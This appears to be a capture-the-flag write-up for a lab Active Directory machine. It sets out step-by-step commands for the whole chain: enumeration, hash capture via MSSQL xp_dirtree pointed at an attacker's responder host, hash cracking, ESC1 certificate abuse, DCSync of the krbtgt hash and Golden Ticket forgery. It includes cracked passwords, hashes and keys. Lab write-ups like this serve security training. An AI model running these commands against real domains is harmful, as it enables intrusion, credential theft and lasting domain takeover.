## Testing

Start: 2026-12-08 09:40

IP:
```IP
10.129.228.253
```
---
ports

```
sudo nmap -p- -Pn -n -vv --min-rate=5000 10.129.228.253 -oA network/nmap_ports
```

![](screenshots/01.png)

DNS, Kerberos, RPC, SMB, LDAP, MSSQL, WinRM -> AD DC

service

```
sudo nmap -p53,88,135,139,389,445,464,593,636,1433,3268,3269,5985,9389,49667,49689,49690,49709,49719 -A -Pn -n -vv --min-rate=5000 10.129.228.253 -oA network/nmap_service
```

![](screenshots/02.png)

- FQDN: `DC.SEQUEL.HTB`
- Domain: `SEQUEL.HTB`
- Hostname: `DC`

![](screenshots/03.png)

MSSQL: Microsoft SQL Server 2019 15.00.2000.00; RTM

![](screenshots/04.png)

- Offsync with DC clock
- SMB message signing required -> No SMB relay

Add FQDN, Domain, Hostname to `/ect/hosts`

![](screenshots/05.png)


SMB

```
nxc smb DC -u '' -p ''
```

![](screenshots/06.png)

- OS: Windows 10 / Server 2019 Build 17763 x64
- Null auth true

```
nxc ldap DC -u '' -p ''
```

![](screenshots/07.png)

- Signing enforced -> No LDAP relay
- No Channel Binding


Sync with DC

```
sudo ntpdate DC
```

![](screenshots/08.png)

Enumerating users via kerberos

```
~/go/bin/kerbrute userenum -d SEQUEL.HTB --dc DC /opt/tools/wordlists/SecLists/Usernames/xato-net-10-million-usernames.txt
```

No result

Guest queries

SMB

```
nxc smb DC -u 'guest' -p '' --shares
```

![](screenshots/09.png)

READ to `Public` share

```
smbclient -U guest //DC.SEQUEL.HTB/Public
```

![](screenshots/10.png)

Exposed PDF file `SQL Server Procedures.pdf`

```
get "SQL Server Procedures.pdf"
```

Open it

![](screenshots/11.png)

Potential Users: `Ryan`, `Tom`, `brandon.brown` (when hover)

Account for DB:
```
PublicUser
```
```
GuestUserCantWrite1
```

Connecting to MSSQL

```
impacket-mssqlclient 'PublicUser:GuestUserCantWrite1@sequel.htb'
```

See no DB, have no privileges

Enumerating users via RID brute

```
nxc mssql DC --local-auth -u 'PublicUser' -p 'GuestUserCantWrite1' --rid-brute
```

![](screenshots/12.png)

Save output to x.txt and clean

```
cat x.txt | cut -d'\' -f2 > objects.txt
```

Copy and save users to users.txt

Check for NPUsers

```
impacket-GetNPUsers SEQUEL.HTB/ -usersfile users.txt -dc-ip DC -format hashcat
```

No result


Start responder

```
sudo responder -I tun0
```

Calling a remote resource from MSSQL

```
xp_dirtree \\10.10.15.221\Share\hello
```

On reponder captured `svc_sql` Net-NTLMv2 hash

![](screenshots/13.png)

```
sql_svc::sequel:f726d81c912adbfa:19822F63DBBD7D66ED84859FE530344D:01010000000000008031635DB486DD01D897C6B7026ADB490000000002000800410059004C00360001001E00570049004E002D00550054004700560037004B004500570057005400380004003400570049004E002D00550054004700560037004B00450057005700540038002E00410059004C0036002E004C004F00430041004C0003001400410059004C0036002E004C004F00430041004C0005001400410059004C0036002E004C004F00430041004C00070008008031635DB486DD010600040002000000080030003000000000000000000000000030000084F0F6297D243384B8302D1F29967DC449037AADCA6053866701139B1D60FCCE0A001000000000000000000000000000000000000900220063006900660073002F00310030002E00310030002E00310035002E003200320031000000000000000000
```

Save to file `sql_svc.hash`

Crack with mode 5600 for Net-NTLMv2 hash

```
hashcat sql_svc.hash rockyou.txt -m 5600
```

![](screenshots/14.png)

Plaintext: `REGGIE1234ronnie`

```
sql_svc
```
```
REGGIE1234ronnie
```

Checking LDAP access

```
nxc ldap DC -u 'sql_svc' -p 'REGGIE1234ronnie'
```

`error on login`

SMB falls to guest

Checking for password reuse

```
nxc smb DC -u users.txt -p 'REGGIE1234ronnie' --continue-on-success
```

No result

Checking other services find out `sql_svc` have permisison over WinRM

```
nxc winrm DC -u 'sql_svc' -p 'REGGIE1234ronnie'
```

![](screenshots/15.png)

Connecting

```
evil-winrm -i DC -u 'sql_svc' -p 'REGGIE1234ronnie'
```
```
whoami ; ipconfig
```

![](screenshots/16.png)

Connected as `sql_svc` to target system `DC` with IP: 10.129.228.253

Navigating system find SQLserver dir which contains a log file

```
cd C:\SQLserver\Logs
```
```
type ERROR*
```

![](screenshots/17.png)

Errors show 2 usernames, but second one dont match with a discovered user and looks more like a password. Using as credential and validating via smb the credential is valid

```
Ryan.Cooper
```
```
NuclearMosquito3
```

```
nxc smb DC -u 'Ryan.Cooper' -p 'NuclearMosquito3'
```

![](screenshots/18.png)

Running BH

Domain refuses to use LDAP, so force LDAPS (`--ldaps`)

```
rusthound-ce -d sequel.htb -u 'Ryan.Cooper' -p 'NuclearMosquito3' -f DC.SEQUEL.HTB -z --ldaps
```

`RustHound-CE Enumeration Completed at 02:13:25 on 12/08/26! Happy Graphing!`

Start web interface

```
curl -L https://ghst.ly/getbhce -o docker-compose.yml
sudo docker compose up
```

Wait a few seconds to start

(To find password in terminal: Ctrl + Shift + F > "Initial Password")

Browse http://localhost:8080/ui/login and login with `admin:<pass>`

Upload ZIP

Explore > SEARCH > "`sql_svc`", "`Ryan.Cooper`" > right click object > Add to Owned

Administration > BloodHound Configuration > Analyze Now

Explore > CYPHER > "Enrollment rights on published certificate templates". Find certificate templates and CA `SEQUEL-DC-CA`

Running certipy

```
certipy-ad find -u 'Ryan.Cooper' -p 'NuclearMosquito3' -target DC -vulnerable
```

`[*] Wrote text output to '20261208022500_Certipy.txt'`

```
batcat 20261208022500_Certipy.txt
```

![](screenshots/19.png)

- Certificate template: `UserAuthentication`
- Domain Users can enroll
- Used for Client Authentication
- Vulnerable to `ESC1` as enrollee supplies subject

ESC1: Enrollee can supply desired account UPN against vulnerable template

Requesting a certificate for the vulnerable template supplying administrator UPN

```
certipy-ad req -u 'Ryan.Cooper@sequel.htb' -p 'NuclearMosquito3' -ca sequel-DC-CA -target 'DC.sequel.htb' -template 'UserAuthentication' -upn 'administrator@sequel.htb' -target DC.sequel.htb -target-ip 10.129.228.253
```

![](screenshots/20.png)

Saved cert `administrator.pfx`

Pass cert to return NTLM hash, need kerberos, make sure sync with KDC

```
certipy auth -pfx administrator.pfx -dc-ip 10.129.228.253
```

![](screenshots/21.png)

```
administrator
```
```NTLM
aad3b435b51404eeaad3b435b51404ee:a52f78e4c751e5f5e17e1e9f3e58f4ee
```

Connect via WinRM

```
evil-winrm -i DC -u administrator -H a52f78e4c751e5f5e17e1e9f3e58f4ee
```

Context and proof

```
whoami ; ipconfig ; type C:\Users\Administrator\Desktop\root.txt
```

![](screenshots/22.png)

Connected as administrator (DA) to target system `DC` with IP: 10.129.228.253

root.txt: `10fe37ec3bc0e256d1fbc8dfbaa605f5`

```
type C:\Users\Ryan.Cooper\Desktop\user.txt
```

![](screenshots/23.png)

user.txt: `cb3a28ec48fd6aea85fe2066b5c0c1eb`

End: 2026-12-08 11:40

Post explotation

Abuse Domain Admin DCSync rights to disclose `krbtgt` account NT hash and kerberos keys

```
impacket-secretsdump SEQUEL.HTB/administrator:@DC -hashes aad3b435b51404eeaad3b435b51404ee:a52f78e4c751e5f5e17e1e9f3e58f4ee -just-dc-user krbtgt
```

![](screenshots/24.png)

NThash: 
```
aad3b435b51404eeaad3b435b51404ee:170710980002a95bc62d176f680a5b40
```

aes256 key:
```
b3f74f6e968fb5d2cf17f36f417bc46259623626953ed30f8faf3cd00b91c8de
```

(DES encrypted key present, minor finding)

With `krbtgt` key can forge Golden Ticket

Get domain SID

```
(Get-ADDomain).DomainSID.Value
```

![](screenshots/25.png)

SID: `S-1-5-21-4078382237-1492182817-2568127209`

Forge Golden Ticket for Administrator DA

```
impacket-ticketer -aesKey b3f74f6e968fb5d2cf17f36f417bc46259623626953ed30f8faf3cd00b91c8de -domain-sid S-1-5-21-4078382237-1492182817-2568127209 -domain SEQUEL.HTB Administrator
```

![](screenshots/26.png)

Saved to `Administrator.ccache`

Edit `/etc/krb5.conf`

```
[libdefaults]
    default_realm = SEQUEL.HTB
    dns_lookup_kdc = false
    dns_lookup_realm = false

[realms]
    SEQUEL.HTB = {
        kdc = DC.SEQUEL.HTB
        admin_server = DC.SEQUEL.HTB
    }

[domain_realm]
    .SEQUEL.HTB = SEQUEL.HTB
    SEQUEL.HTB = SEQUEL.HTB
```

Export ticket

```
export KRB5CCNAME=Administrator.ccache
```

Use via WinRM

```
evil-winrm -r SEQUEL.HTB -K Administrator.ccache -i DC.SEQUEL.HTB
```

![](screenshots/27.png)

Connected as administrator DA to target system DC with IP: 10.129.228.253

Having `krbtgt` account controlled enables persistence as the attacker can forge tickets offline that allow arbitrary identity and group membership, with long lifetime (10 years) and surviving account password resets. This is essentially game over for the domain until `krbtgt` account password is rotated twice, and of course all compromised domain account passwords.

---
#### Post-testing
##### Timeframe
Start: 2026-12-08 09:40
End: 2026-12-08 11:40

Total time: 2h
##### Techniques
- Capture SQL service account hash via MSSQL `xp_dirtree` pointing at attacker system running rogue SMB server (responder) 
- Reading SQLserver logs -> Disclose credential in history log
- Abusing ESC1 template -> Administrator
- Post exploitation & persistance, Golden Ticket
